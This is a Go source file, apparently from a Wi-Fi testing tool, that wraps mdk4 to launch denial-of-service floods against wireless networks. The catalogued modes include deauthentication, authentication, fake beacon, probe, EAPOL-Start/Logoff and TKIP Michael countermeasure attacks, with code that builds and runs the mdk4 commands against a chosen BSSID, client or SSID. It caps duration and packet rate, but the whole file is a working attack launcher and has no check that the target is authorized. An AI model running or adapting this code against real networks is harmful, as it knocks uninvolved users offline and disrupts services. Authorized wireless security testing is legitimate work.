package attack

import (
	"context"
	"errors"
	"fmt"
	"strconv"
	"strings"
	"time"

	"github.com/addxemmm/wifi-test-tool/internal/job"
	"github.com/addxemmm/wifi-test-tool/internal/sysop"
	"github.com/addxemmm/wifi-test-tool/internal/wifi"
)

// DoSMode describes one mdk4-based availability test.
type DoSMode struct {
	ID             string `json:"id"`
	Name           string `json:"name"`
	Tool           string `json:"tool"`
	Description    string `json:"description"`
	AcceptsBSSID   bool   `json:"accepts_bssid"`
	RequiresBSSID  bool   `json:"requires_bssid"`
	AcceptsClient  bool   `json:"accepts_client"`
	AcceptsSSID    bool   `json:"accepts_ssid"`
	RequiresSSID   bool   `json:"requires_ssid"`
	AcceptsPPS     bool   `json:"accepts_pps"`
	AcceptsChannel bool   `json:"accepts_channel"`
	DefaultPPS     int    `json:"default_pps,omitempty"`
}

// DoSModes is the supported Wi-Fi DoS test catalog.
var DoSModes = []DoSMode{
	{
		ID: "deauth_flood", Name: "DeAuth / Disassoc 泛洪", Tool: "mdk4 d",
		Description:  "持续向目标 AP 或指定客户端发送 DeAuth/Disassociation 帧，使其断网（可按 BSSID/客户端限定范围）。",
		AcceptsBSSID: true, AcceptsClient: true, AcceptsSSID: true, AcceptsPPS: true, AcceptsChannel: true,
	},
	{
		ID: "auth_flood", Name: "Authentication 泛洪", Tool: "mdk4 a",
		Description:  "向 AP 发送大量认证帧，占用关联表/状态机资源，测试 AP 对认证洪泛的抵抗能力。",
		AcceptsBSSID: true, AcceptsPPS: true, AcceptsChannel: true, DefaultPPS: 400,
	},
	{
		ID: "beacon_flood", Name: "Beacon 泛洪（伪造热点）", Tool: "mdk4 b",
		Description: "生成大量伪造 Beacon 帧（随机 SSID 或指定 SSID），测试客户端/扫描器抗干扰与漫游策略。",
		AcceptsSSID: true, AcceptsPPS: true, AcceptsChannel: true, DefaultPPS: 100,
	},
	{
		ID: "probe_flood", Name: "Probe Request 泛洪", Tool: "mdk4 p",
		Description:  "持续发送指定 SSID 的 Probe Request，测试 AP 对探测请求泛洪的响应能力。",
		AcceptsBSSID: true, AcceptsSSID: true, RequiresSSID: true, AcceptsPPS: true, AcceptsChannel: true, DefaultPPS: 400,
	},
	{
		ID: "eapol_start", Name: "EAPOL Start 泛洪", Tool: "mdk4 e",
		Description:  "向 WPA AP 注入大量 EAPOL-Start 帧，制造大量虚假认证会话，消耗 AP 会话资源。",
		AcceptsBSSID: true, RequiresBSSID: true, AcceptsPPS: true, AcceptsChannel: true, DefaultPPS: 400,
	},
	{
		ID: "eapol_logoff", Name: "EAPOL Logoff 泛洪", Tool: "mdk4 e -l",
		Description:  "注入伪造的 EAPOL-Logoff 帧，使 WPA 客户端被强制下线。",
		AcceptsBSSID: true, RequiresBSSID: true, AcceptsPPS: true, AcceptsChannel: true, DefaultPPS: 400,
	},
	{
		ID: "tkip_michael", Name: "TKIP Michael 计数器措施攻击", Tool: "mdk4 m -j",
		Description:  "针对使用 TKIP 的 AP 触发 Michael 计数器措施，使 AP 停止转发约 60 秒（验证 TKIP 风险）。",
		AcceptsBSSID: true, RequiresBSSID: true, AcceptsPPS: true, AcceptsChannel: true, DefaultPPS: 400,
	},
}

// DoSRequest configures a bounded flood test.
type DoSRequest struct {
	Mode        string `json:"mode"`
	Interface   string `json:"interface"`
	BSSID       string `json:"bssid,omitempty"`
	Client      string `json:"client,omitempty"`
	SSID        string `json:"ssid,omitempty"`
	PPS         int    `json:"pps,omitempty"`
	Channel     int    `json:"channel,omitempty"`
	Force       bool   `json:"force,omitempty"`
	DurationSec int    `json:"duration_sec"`
}

// DoSModeByID returns a mode descriptor.
func DoSModeByID(id string) (DoSMode, bool) {
	for _, m := range DoSModes {
		if m.ID == id {
			return m, true
		}
	}
	return DoSMode{}, false
}

// StartDoS queues a bounded mdk4 job. The monitor interface is created on
// the same phy and removed automatically when the job ends.
func (s *Service) StartDoS(ctx context.Context, req DoSRequest) (*job.Job, error) {
	mode, ok := DoSModeByID(req.Mode)
	if !ok {
		return nil, &wifi.ValidationError{Field: "mode", Message: "unknown DoS mode"}
	}
	if err := wifi.ValidateInterfaceName(req.Interface); err != nil {
		return nil, err
	}
	if strings.TrimSpace(req.BSSID) != "" {
		bssid, err := wifi.NormalizeMAC(req.BSSID)
		if err != nil {
			return nil, err
		}
		req.BSSID = bssid
	}
	if req.BSSID == "" && mode.RequiresBSSID {
		return nil, &wifi.ValidationError{Field: "bssid", Message: "this mode requires a target BSSID"}
	}
	if strings.TrimSpace(req.Client) != "" {
		client, err := wifi.NormalizeMAC(req.Client)
		if err != nil {
			return nil, &wifi.ValidationError{Field: "client", Message: "invalid client MAC address"}
		}
		req.Client = client
	}
	if req.SSID != "" {
		if err := wifi.ValidateSSID(req.SSID); err != nil {
			return nil, err
		}
	} else if mode.RequiresSSID {
		return nil, &wifi.ValidationError{Field: "ssid", Message: "this mode requires an SSID"}
	}
	if req.Channel < 0 || (req.Channel > 0 && !wifi.ValidChannel(req.Channel)) {
		return nil, &wifi.ValidationError{Field: "channel", Message: "unsupported Wi-Fi channel"}
	}
	if err := wifi.RejectIfUplink(ctx, s.runner, req.Interface, req.Force); err != nil {
		return nil, err
	}
	if req.PPS < 0 || req.PPS > 10000 {
		return nil, &wifi.ValidationError{Field: "pps", Message: "pps must be between 0 and 10000"}
	}
	duration := req.DurationSec
	if duration == 0 {
		duration = 60
	}
	if duration < 5 || duration > 600 {
		return nil, &wifi.ValidationError{Field: "duration_sec", Message: "duration_sec must be between 5 and 600"}
	}
	title := fmt.Sprintf("%s (%s, %ds)", mode.Name, req.Interface, duration)
	// The bounded flood window starts only after the monitor interface is
	// ready: a setup failure or timeout must not be reported as a successful
	// timeout-driven run by job.Manager.
	spec := job.Spec{}
	return s.jobs.Start(ctx, "dos", title, "", spec, func(runCtx context.Context, j *job.Job) (map[string]any, error) {
		setupCtx, setupCancel := context.WithTimeout(runCtx, 30*time.Second)
		mon, err := wifi.AcquireMonitor(setupCtx, s.runner, req.Interface)
		if err != nil {
			setupCancel()
			return nil, err
		}
		defer mon.Close()
		if req.Channel > 0 {
			if err := wifi.SetMonitorChannel(setupCtx, s.runner, mon.Name, req.Channel); err != nil {
				j.Logf("[warn] set monitor channel %d: %v", req.Channel, err)
			}
		}
		setupCancel()
		if err := runCtx.Err(); err != nil {
			return nil, err
		}
		floodCtx, floodCancel := context.WithTimeout(runCtx, time.Duration(duration)*time.Second)
		defer floodCancel()
		args := buildDoSMdk4Args(req, mon.Name)
		j.Logf("$ %s", sysop.FormatCommand("mdk4", args...))
		j.Logf("[*] %s (%s) — bounded test for %ds", mode.Name, mode.Tool, duration)
		cmd := sysop.NewCommand(floodCtx, []string{"TERM=dumb"}, "mdk4", args...)
		cmd.Stdout = j
		cmd.Stderr = j
		waitErr := cmd.Run()
		code, _ := exitCodeOf(waitErr)
		j.SetExitCode(code)
		result := map[string]any{
			"mode":              req.Mode,
			"tool":              mode.Tool,
			"interface":         req.Interface,
			"monitor_interface": mon.Name,
			"bssid":             req.BSSID,
			"client":            req.Client,
			"ssid":              req.SSID,
			"pps":               req.PPS,
			"channel":           req.Channel,
			"duration_sec":      duration,
			"exit_code":         code,
		}
		if runCtx.Err() != nil {
			return result, runCtx.Err()
		}
		if errors.Is(floodCtx.Err(), context.DeadlineExceeded) {
			// Deadline is a successful completion for bounded tests; mdk4 is
			// terminated by the context, so report a clean exit code.
			j.SetExitCode(0)
			result["exit_code"] = 0
			result["terminated_by_timeout"] = true
			return result, nil
		}
		if waitErr != nil {
			if code != 0 && code != -1 {
				return result, fmt.Errorf("mdk4 exited with code %d", code)
			}
			return result, fmt.Errorf("mdk4: %w", waitErr)
		}
		return result, nil
	}), nil
}

func buildDoSMdk4Args(req DoSRequest, monInterface string) []string {
	args := []string{monInterface}
	pps := func() {
		if req.PPS > 0 {
			args = append(args, "-s", strconv.Itoa(req.PPS))
		}
	}
	switch req.Mode {
	case "deauth_flood":
		args = append(args, "d")
		if req.BSSID != "" {
			args = append(args, "-B", req.BSSID)
		}
		if req.SSID != "" {
			args = append(args, "-E", req.SSID)
		}
		if req.Client != "" {
			args = append(args, "-S", req.Client)
		}
		if req.Channel > 0 {
			args = append(args, "-c", strconv.Itoa(req.Channel))
		}
		pps()
	case "auth_flood":
		args = append(args, "a")
		if req.BSSID != "" {
			args = append(args, "-a", req.BSSID)
		}
		args = append(args, "-m")
		pps()
	case "beacon_flood":
		args = append(args, "b")
		if req.SSID != "" {
			args = append(args, "-n", req.SSID)
		}
		if req.Channel > 0 {
			args = append(args, "-c", strconv.Itoa(req.Channel))
		}
		pps()
	case "probe_flood":
		args = append(args, "p", "-e", req.SSID)
		if req.BSSID != "" {
			args = append(args, "-t", req.BSSID)
		}
		pps()
	case "eapol_start":
		args = append(args, "e", "-t", req.BSSID)
		pps()
	case "eapol_logoff":
		args = append(args, "e", "-l", "-t", req.BSSID)
		pps()
	case "tkip_michael":
		args = append(args, "m", "-j", "-t", req.BSSID)
		pps()
	}
	return args
}
